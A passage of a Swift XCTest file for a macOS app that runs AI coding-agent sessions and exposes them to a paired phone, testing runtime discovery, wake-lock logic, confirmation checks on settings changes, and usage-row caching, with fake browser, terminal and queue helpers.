            scheduleRepository: InMemoryScheduledTaskRepository(snapshot: ScheduleSnapshot(schedules: schedules)),
            restoresIndexOnLaunch: false)
    }


    private func waitUntilAsync(timeout: Duration = testWaitLimit, _ condition: () async -> Bool,
                                file: StaticString = #filePath, line: UInt = #line) async throws {
        let deadline = ContinuousClock.now + timeout
        while await !condition() {
            guard ContinuousClock.now < deadline else { return XCTFail("Condition not met in time", file: file, line: line) }
            try await Task.sleep(for: .milliseconds(10))
        }
    }

    func testHostAccountsReadDiscoveredRuntimesWithoutScanningAndShowAFreshScan() async throws {
        let root = FileManager.default.temporaryDirectory.appending(path: "remote-runtime-scan-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        let first = root.appending(path: "claude"), second = root.appending(path: "claude-next")
        for url in [first, second] {
            try Data("#!/bin/sh\necho 2.1.80\n".utf8).write(to: url)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: url.path(percentEncoded: false))
        }
        let scans = CandidateScans(first)
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteRuntimeScan")))
        let runtimeSelections = RuntimeSelectionStore(defaults: defaults, candidates: { scans.urls(for: $0) })
        let model = AppModel(store: SessionStore(repository: InMemorySessionRepository()), runtimeSelections: runtimeSelections,
                             preferences: defaults, restoresIndexOnLaunch: false)
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        await (bridge as any RemoteBridge).setWatchingHostAccounts(true)
        let scansAtLaunch = scans.count
        func claudeChoices() -> [String] {
            bridge.hostAccountsState(in: model).harnesses.first { $0.harness == "claude-code" }?.choices.map(\.label) ?? []
        }

        for _ in 0..<20 {
            _ = try await bridge.hostAccounts(refreshHarnesses: []).get()
            bridge.hostAccountsMayHaveChanged()
        }
        XCTAssertEqual(scans.count, scansAtLaunch)
        XCTAssertEqual(claudeChoices().count, 2)

        let signalsBefore = signals.changes.count
        scans.add(second)
        await runtimeSelections.findNewest()
        XCTAssertEqual(scans.count, scansAtLaunch + 1)
        XCTAssertEqual(claudeChoices().count, 3)
        try await waitUntil { signals.changes.dropFirst(signalsBefore).contains { $0 == .hostAccounts } }
        await (bridge as any RemoteBridge).setWatchingHostAccounts(false)
        await model.shutdown()
    }

    func testAPairedPhoneKeepsTheMacAwakeWhileATaskWaitsOnAnApproval() {
        let folder = URL(filePath: "/tmp/remote-bridge-fixture", directoryHint: .isDirectory)
        let waiting = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                    title: "Approve", status: .waitingForApproval)
        let idle = SessionRecord(harness: .codex, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/codex"),
                                 title: "Idle", status: .ready)
        XCTAssertFalse(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: false, sessions: [waiting]),
                       "Without a phone, waiting is not working, as in the Codex app")
        XCTAssertTrue(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: true, sessions: [waiting, idle]))
        XCTAssertFalse(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: true, sessions: [idle]))
        XCTAssertTrue(AppModel.keepsMacAwake(hasRunningWork: true, phoneCanAnswer: false, sessions: [idle]))
    }

    func testHostSettingsBridgeValidatesMutationsAndSignalsChanges() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-settings-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: folder) }
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)

        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeSettings")))
        let runtimes = RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false)
        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: runtimes,
            preferences: defaults,
            restoresIndexOnLaunch: false)
        let instructions = YardletInstructionsStore(directory: folder.appending(path: "instructions"), defaults: defaults)
        instructions.text = "Prefer small diffs."
        model.yardletInstructions = instructions
        model.routingEvaluation = RoutingEvaluationStore(directory: folder.appending(path: "evaluation"), defaults: defaults)
        model.lidSleepHelper = LidSleepHelper(backend: FakeLidSleepHelperBackend(status: .needsApproval))
        model.tokenUsage = TokenUsageCenter(
            directory: folder.appending(path: "usage"),
            summary: TokenUsageSummary(days: [], groups: [:], updatedAt: Date()))

        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }

        let initial = try await bridge.hostSettings().get()
        XCTAssertNotNil(initial.values["follow_up_behavior"])
        XCTAssertNotNil(initial.values["memory_saver"])
        XCTAssertNil(initial.values["language"], "Client-local language is excluded from host Settings")
        XCTAssertNil(initial.values["check_for_updates"], "Client-local update check is excluded from host Settings")
        XCTAssertEqual(initial.instructions?.text, "Prefer small diffs.")
        XCTAssertEqual(initial.instructions?.hasEvaluation, true)
        XCTAssertEqual(initial.lidHelperStatus, "needsApproval")

        let localRefusal = await bridge.setHostSetting(setting: "language", value: "ko", confirmed: true)
        guard case let .failure(localError) = localRefusal else { return XCTFail("Expected client-local setting refusal") }
        XCTAssertEqual(localError.code, .notAllowed)

        let unconfirmed = await bridge.setHostSetting(setting: "agent_browser_tools", value: "off", confirmed: false)
        guard case let .failure(unconfirmedError) = unconfirmed else { return XCTFail("Expected unconfirmed refusal") }
        XCTAssertEqual(unconfirmedError.code, .notAllowed)
        let confirmed = try await bridge.setHostSetting(setting: "agent_browser_tools", value: "off", confirmed: true).get()
        XCTAssertEqual(confirmed.values["agent_browser_tools"], "off")

        let lidRefusal = await bridge.setHostSetting(setting: "keep_working_with_lid_closed", value: "on", confirmed: true)
        guard case let .failure(lidError) = lidRefusal else { return XCTFail("Expected lid helper refusal") }
        XCTAssertEqual(lidError.code, .notAllowed)

        model.lidSleepHelper = LidSleepHelper(backend: FakeLidSleepHelperBackend(status: .ready))
        let lidAllowed = try await bridge.setHostSetting(setting: "keep_working_with_lid_closed", value: "on", confirmed: true).get()
        XCTAssertEqual(lidAllowed.values["keep_working_with_lid_closed"], "on")

        await bridge.setWatchesHostSettings(true)
        let followUp = try await bridge.setHostSetting(setting: "follow_up_behavior", value: "queue", confirmed: false).get()
        XCTAssertEqual(followUp.values["follow_up_behavior"], "queue")
        XCTAssertEqual(defaults.string(forKey: FollowUpMode.preferenceKey), "queue")
        try await waitUntilAsync { signals.changes.contains(.hostSettings) }

        let savedInstructions = try await bridge.saveHostInstructions(text: "Run focused tests first.").get()
        XCTAssertEqual(savedInstructions.instructions?.text, "Run focused tests first.")
        XCTAssertEqual(instructions.text, "Run focused tests first.")
        let oversized = await bridge.saveHostInstructions(text: String(repeating: "x", count: 70_000))
        guard case let .failure(oversizedError) = oversized else { return XCTFail("Expected oversized refusal") }
        XCTAssertEqual(oversizedError.code, .tooLarge)

        await bridge.setWatchesHostSettings(false)
        await model.shutdown()
    }

    func testHostUsageRowsAreReadAgainOnlyWhenWhatTheyShowChanges() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-usage-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: folder) }
        let workspace = folder.appending(path: "app", directoryHint: .isDirectory).standardizedFileURL
        let session = SessionRecord(harness: .claudeCode, workspaceURL: workspace, runtimeExecutableURL: URL(filePath: "/usr/bin/true"),
                                    title: "First title", providerSessionID: "provider")
        let store = SessionStore(repository: InMemorySessionRepository(sessions: [session]))
        try await store.restore()
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeUsageRows")))
        let runtimes = RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false)
        let model = AppModel(store: store, runtimeSelections: runtimes, preferences: defaults, restoresIndexOnLaunch: false)

        func counts(requests: Int) -> TokenUsageSummary {
            var amount = TokenUsageAmount()
            amount.requests = requests
            let tasks: [TokenUsageSummary.Key: TokenUsageAmount] = [
                TokenUsageSummary.Key(harness: .claudeCode, value: "provider", folder: workspace.path): amount,
                TokenUsageSummary.Key(harness: .claudeCode, value: "nested", folder: workspace.appending(path: "packages/web").path): amount,
                TokenUsageSummary.Key(harness: .claudeCode, value: "outside", folder: folder.appending(path: "tools").standardizedFileURL.path): amount
            ]
            return TokenUsageSummary(days: [], groups: [.month: [.task: tasks]], updatedAt: Date())
        }
        model.tokenUsage = TokenUsageCenter(directory: folder.appending(path: "usage"), summary: counts(requests: 1))
        let bridge = AppModelRemoteBridge(model: model)
        func rows(_ grouping: TokenUsageGrouping) -> [RemoteHostSettings.Usage.Row] {
            bridge.buildHostSettings(in: model).usage?.rows[TokenUsageRange.month.rawValue]?[grouping.rawValue] ?? []
        }

        XCTAssertEqual(Set(rows(.task).map(\.title)), ["First title", "web", "tools"])
        XCTAssertEqual(Set(rows(.project).map(\.title)), ["app", "tools"], "A folder counts with the nearest project above it")
        try await store.updateSession(id: session.id, status: .running)
        _ = rows(.task)
        XCTAssertEqual(bridge.hostUsageRowBuilds, 1, "Nothing the rows show changed")

        try await store.renameSession(id: session.id, title: "Second title")
        XCTAssertEqual(Set(rows(.task).map(\.title)), ["Second title", "web", "tools"])
        XCTAssertEqual(bridge.hostUsageRowBuilds, 2)

        let project = try XCTUnwrap(model.projects.project(containingRoot: workspace))
        model.projects.rename(project.id, to: "Renamed")
        XCTAssertEqual(rows(.project).first { $0.id == project.id.uuidString }?.title, "Renamed")
        XCTAssertEqual(bridge.hostUsageRowBuilds, 3)

        model.tokenUsage.receive(counts(requests: 5))
        XCTAssertEqual(rows(.project).first { $0.id == project.id.uuidString }?.amount.requests, 10)
        XCTAssertEqual(bridge.hostUsageRowBuilds, 4)
        await model.shutdown()
    }
}

@MainActor
private extension Result {
    var failure: Failure? {
        if case let .failure(failure) = self { return failure }
        return nil
    }
}

@MainActor
final class VaultValueNotes: AgentToolLaunchProviding {
    private(set) var values: [String] = []

    func agentToolServer(for localSessionID: UUID, workspaceRoots: [URL],
                         connectorScope: ConnectorTaskScope?) -> AgentToolServerLaunch? { nil }
    func releaseAgentTools(for localSessionID: UUID) {}
    func noteVaultValues(_ values: [String?]) { self.values += values.compactMap { $0 } }
}

final class AnsweringHostConnection: BrowserHostConnection {
    var eventHandler: ((BrowserHostEvent) -> Void)?
    private(set) var sent: [BrowserHostCommand] = []
    private(set) var calls: [(method: String, params: JSONValue)] = []
    var layout = (width: 1280.0, height: 800.0, pageY: 0.0, ratio: 2.0)
    var scrollBars = (width: 0.0, height: 0.0)
    var answersFrameTree = true
    var frameTree: String?
    var focusedField = "other"
    var onCall: ((String) -> Void)?
    var refuses: Set<String> = []
    var copiedText: String?
    var screenshotData: Data?
    var answer: ((_ method: String, _ params: JSONValue) -> String?)?
    var holdsPage = false
    private var heldReplies: [() -> Void] = []

    func send(_ command: BrowserHostCommand) {
        sent.append(command)
        if case .closeChromiumWindows = command, holdsPage {
            holdsPage = false
            heldReplies.forEach { $0() }
            heldReplies = []
        }
        guard case .devTools(let tab, let message) = command,
              let object = try? JSONDecoder().decode(JSONValue.self, from: Data(message.utf8)),
              let id = object["id"]?.integerValue, let method = object["method"]?.stringValue else { return }
        calls.append((method, object["params"] ?? .object([:])))
        onCall?(method)
        let result: String = if let answered = answer?(method, object["params"] ?? .object([:])) { answered } else { switch method {
        case "Page.getLayoutMetrics":
            #"{"cssVisualViewport":{"clientWidth":\#(layout.width),"clientHeight":\#(layout.height),"pageX":0,"pageY":\#(layout.pageY)}}"#
        case "Runtime.evaluate" where object["params"]?["expression"]?.stringValue?.contains("activeElement") == true:
            #"{"result":{"type":"string","value":"\#(focusedField)"}}"#
        case "Page.createIsolatedWorld": #"{"executionContextId":7}"#
        case "Page.getFrameTree" where answersFrameTree && frameTree != nil: frameTree ?? ""
        case "Runtime.evaluate" where object["params"]?["expression"]?.stringValue?.contains("navigator.userAgent") == true:
            #"{"result":{"type":"object","value":["Mozilla/5.0 (Macintosh) Chrome/154.0.0.0 Safari/537.36",[]]}}"#
        case "Runtime.evaluate" where object["params"]?["expression"]?.stringValue?.contains("innerWidth") == true:
            #"{"result":{"type":"object","value":[\#(layout.ratio),\#(layout.width + scrollBars.width),\#(layout.height + scrollBars.height)]}}"#
        case "Runtime.evaluate": #"{"result":{"type":"number","value":\#(layout.ratio)}}"#
        case "Page.captureScreenshot": #"{"data":"\#((screenshotData ?? Data("JPEG".utf8)).base64EncodedString())"}"#
        case "Runtime.callFunctionOn" where object["params"]?["functionDeclaration"]?.stringValue?.contains("ClipboardEvent") == true:
            #"{"result":{"type":"object","value":\#(copiedText.map { RemoteJSON.string(["text": $0]) } ?? "null")}}"#
        case "Page.addScriptToEvaluateOnNewDocument": #"{"identifier":"9"}"#
        case "Page.getFrameTree" where answersFrameTree:
            #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"https://github.com/login"}}}"#
        case "Page.getFrameTree": #"{"frameTree":{"frame":{}}}"#
        default: "{}"
        } }
        let answer = refuses.contains(method) ? #"{"id":\#(id),"error":{"code":-32000,"message":"refused"}}"#
            : #"{"id":\#(id),"result":\#(result)}"#
        let trusted = #"{"method":"\#(VaultPageCertificate.event)","params":{"visibleSecurityState":{"certificateSecurityState":{}}}}"#
        let reply = { [weak self] in
            DispatchQueue.main.async { [weak self] in
                MainActor.assumeIsolated {
                    if method == "Security.enable" { self?.eventHandler?(.devTools(tab: tab, message: .text(trusted))) }
                    self?.eventHandler?(.devTools(tab: tab, message: .text(answer)))
                }
            }
        }
        if holdsPage { heldReplies.append(reply) } else { reply() }
    }

    func terminate() {}

    func visibility(of tab: BrowserTab) -> [Bool] {
        sent.compactMap { if case .visibility(let id, let hidden) = $0, id == tab.id { hidden } else { nil } }
    }
}

@MainActor
final class RecordingExternalApps: BrowserExternalApps {
    private(set) var opened: [URL] = []
    func appName(for url: URL) -> String? { "Mail" }
    func open(_ url: URL) { opened.append(url) }
}

private final class CandidateScans: @unchecked Sendable {
    private let lock = NSLock()
    private var claude: [URL]
    private var scanned = 0

    init(_ url: URL) { claude = [url] }
    func add(_ url: URL) { lock.withLock { claude.append(url) } }
    func urls(for harness: HarnessKind) -> [URL] {
        guard harness == .claudeCode else { return [] }
        return lock.withLock {
            scanned += 1
            return claude
        }
    }
    var count: Int { lock.withLock { scanned } }
}

final class SignalRecorder: @unchecked Sendable {
    private let lock = NSLock()
    private var recorded: [RemoteBridgeChange] = []
    func record(_ change: RemoteBridgeChange) { lock.withLock { recorded.append(change) } }
    var changes: [RemoteBridgeChange] { lock.withLock { recorded } }
}

private extension RemoteEvent {
    static func items(_ items: [RemoteItem]) -> RemoteEvent {
        var event = RemoteEvent(.conversationReset)
        event.items = items
        return event
    }
}

final class InMemoryRemoteQueueRepository: CodexQueueRepository {
    private var queues: [UUID: [QueuedFollowUp]] = [:]
    private var paused = Set<UUID>()
    private var shell: [UUID: [ClaudeShellDelivery]] = [:]

    func load(for sessionID: UUID) -> [QueuedFollowUp] { queues[sessionID] ?? [] }
    func save(_ queue: [QueuedFollowUp], for sessionID: UUID) { queues[sessionID] = queue }
    func remove(for sessionID: UUID) {
        queues[sessionID] = nil
        paused.remove(sessionID)
    }
    func isPaused(for sessionID: UUID) -> Bool { paused.contains(sessionID) }
    func setPaused(_ isPaused: Bool, for sessionID: UUID) {
        if isPaused { paused.insert(sessionID) } else { paused.remove(sessionID) }
    }
    func loadShellDeliveries(for sessionID: UUID) -> [ClaudeShellDelivery] { shell[sessionID] ?? [] }
    func saveShellDeliveries(_ deliveries: [ClaudeShellDelivery], for sessionID: UUID) { shell[sessionID] = deliveries }
}

private actor PausedTerminalSink {
    private(set) var bytes = Data()
    private(set) var isPaused = false
    private(set) var hasExited = false
    private(set) var exitCode: Int32?
    private var continuation: CheckedContinuation<Void, Never>?
    private var released = false
    func accept(_ update: RemoteTerminalUpdate) async {
        switch update {
        case let .output(data):
            bytes.append(data)
            if !isPaused, !released, bytes.count >= 300_000 {
                isPaused = true
                await withCheckedContinuation { continuation = $0 }
            }
        case .resized: break
        case let .exited(status): exitCode = status; hasExited = true
        }
    }
    func resume() { released = true; continuation?.resume(); continuation = nil }
}

private extension Array where Element == BrowserHostCommand {
    var leavingDrivers: [BrowserHostCommand] {
        filter {
            switch $0 {
            case .drivenByAgent, .audioMuted: false
            default: true
            }
        }
    }
}
